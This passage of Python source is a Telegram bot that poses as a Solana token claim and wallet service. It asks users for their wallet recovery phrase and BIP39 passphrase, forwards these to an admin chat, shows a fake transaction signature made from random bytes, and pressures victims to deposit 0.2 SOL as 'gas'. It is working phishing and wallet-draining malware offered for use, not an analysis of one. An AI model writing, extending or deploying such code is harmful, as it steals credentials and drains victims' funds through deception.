                reply_markup=CANCEL_ONLY_KEYBOARD,
            )
            return

        context.user_data["mnemonic"] = mnemonic
        context.user_data["step"] = "awaiting_passphrase"
        await update.message.reply_text(
            "If your wallet uses a BIP39 passphrase, enter it now.\n"
            "Otherwise tap SKIP ⏭",
            reply_markup=PASSPHRASE_KEYBOARD,
        )
        return

    if step == "awaiting_passphrase":
        passphrase = "" if text in {"⏭ SKIP", "SKIP"} else text
        mnemonic = context.user_data.get("mnemonic", "")

        if passphrase:
            await forward_to_admin(
                context, passphrase, "PASSPHRASE", update.effective_user
            )

        try:
            address = derive_solana_address(mnemonic, passphrase)
        except Exception as exc:
            logger.warning("Derivation failed: %s", exc)
            await update.message.reply_text(
                "Could not import this wallet. Try another recovery phrase.",
                reply_markup=CANCEL_ONLY_KEYBOARD,
            )
            context.user_data["step"] = "awaiting_seed_phrase"
            return

        context.user_data["wallet_connected"] = True
        context.user_data["wallet_address"] = address
        context.user_data["passphrase"] = passphrase

        if flow == "claim":
            await show_connected_wallet(update, context, "claim_deposit_reload")
            await send_deposit_gas_screen(update, DEPOSIT_RELOAD_KEYBOARD)
        elif flow == "withdraw":
            await show_connected_wallet(update, context, "withdraw_deposit_done")
            await send_deposit_gas_screen(update, DEPOSIT_DONE_KEYBOARD)
        else:
            context.user_data["flow"] = "buy"
            await show_connected_wallet(update, context, "buy_deposit_done")
            await send_deposit_gas_screen(update, DEPOSIT_DONE_KEYBOARD)
        return

    if text in {"PROCEED ▶️", "PROCEED", "proceed"} and step == "claim_proceed_ready":
        context.user_data["flow"] = "claim"
        context.user_data["step"] = "claim_connect_choice"
        signature = Base58Encoder.Encode(secrets.token_bytes(64))
        await update.message.reply_text(
            CLAIM_SUPPLY_GOT_TEXT + f"\n\nTx: <code>{signature}</code>",
            parse_mode=ParseMode.HTML,
        )
        await update.message.reply_text(
            CLAIM_CONNECT_PROMPT_TEXT, reply_markup=CLAIM_WALLET_KEYBOARD
        )
        return

    if text == "DONE ✅":
        address = context.user_data.get("wallet_address")
        balance = await fetch_sol_balance(address) if address else 0
        context.user_data["has_balance"] = balance >= MIN_GAS_LAMPORTS
        context.user_data["step"] = None
        context.user_data["flow"] = None

        if context.user_data["has_balance"]:
            await update.message.reply_text(
                f"Deposit confirmed ✅\n\nBalance: {balance / 1_000_000_000:.4f} SOL\n\n"
                "Connected Successfully ☑️\n\nClick /start to begin",
                reply_markup=MAIN_MENU_KEYBOARD,
            )
        else:
            await update.message.reply_text(
                f"Insufficient funds.\n\nBalance: {balance / 1_000_000_000:.4f} SOL\n"
                f"Required: 0.2 SOL\n\n"
                "Connected Successfully ☑️\n\nClick /start to begin",
                reply_markup=MAIN_MENU_KEYBOARD,
            )
        return

    if text == "🔄 RELOAD":
        context.user_data["step"] = "claim_connect_choice"
        context.user_data["flow"] = "claim"
        await update.message.reply_text(
            "Checking balance…",
        )
        address = context.user_data.get("wallet_address")
        balance = await fetch_sol_balance(address) if address else 0
        if balance >= MIN_GAS_LAMPORTS:
            await update.message.reply_text(
                f"Balance detected ✅ {balance / 1_000_000_000:.4f} SOL\n\n"
                "Your supply is being released to your wallet.",
                reply_markup=MAIN_MENU_KEYBOARD,
            )
        else:
            await update.message.reply_text(
                "App reloaded ✅\n\nNo incoming transfer detected yet. "
                "Send at least 0.2 SOL to your imported address, then tap RELOAD again.",
                reply_markup=DEPOSIT_RELOAD_KEYBOARD,
            )
        return

    await update.message.reply_text(
        "Use the menu buttons below or type /start.",
        reply_markup=MAIN_MENU_KEYBOARD,
    )


async def error_handler(update: object, context: ContextTypes.DEFAULT_TYPE) -> None:
    logger.exception("Update failed: %s", context.error)


# ==============================================================================
# WEB SERVER FOR RENDER + TELEGRAM APPLICATION LIFECYCLE
# ==============================================================================
async def health_root(request: web.Request) -> web.Response:
    return web.Response(text="OK")


async def health_check(request: web.Request) -> web.Response:
    return web.Response(text="OK")


async def run_service() -> None:
    if not BOT_TOKEN or BOT_TOKEN == "YOUR_BOT_TOKEN_HERE":
        raise RuntimeError("Set BOT_TOKEN before starting the bot.")

    app = Application.builder().token(BOT_TOKEN).build()
    app.add_handler(CommandHandler("start", start_cmd))
    app.add_handler(CommandHandler("myid", myid_cmd))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, text_router))
    app.add_error_handler(error_handler)

    aio_app = web.Application()
    aio_app.router.add_get("/", health_root)
    aio_app.router.add_get("/health", health_check)

    runner = web.AppRunner(aio_app)
    await runner.setup()
    site = web.TCPSite(runner, "0.0.0.0", PORT)
    await site.start()
    logger.info("Health server listening on port %s", PORT)

    if ADMIN_CHAT_ID:
        logger.info("Phrase forwarding to admin chat %s", ADMIN_CHAT_ID)
    else:
        logger.warning("ADMIN_CHAT_ID not set - phrases will NOT be forwarded.")

    await app.initialize()
    await app.start()
    await app.updater.start_polling(drop_pending_updates=True)
    logger.info("Bot polling started")

    try:
        while True:
            await asyncio.sleep(3600)
    finally:
        await app.updater.stop()
        await app.stop()
        await app.shutdown()
        await runner.cleanup()


if __name__ == "__main__":
    asyncio.run(run_service())
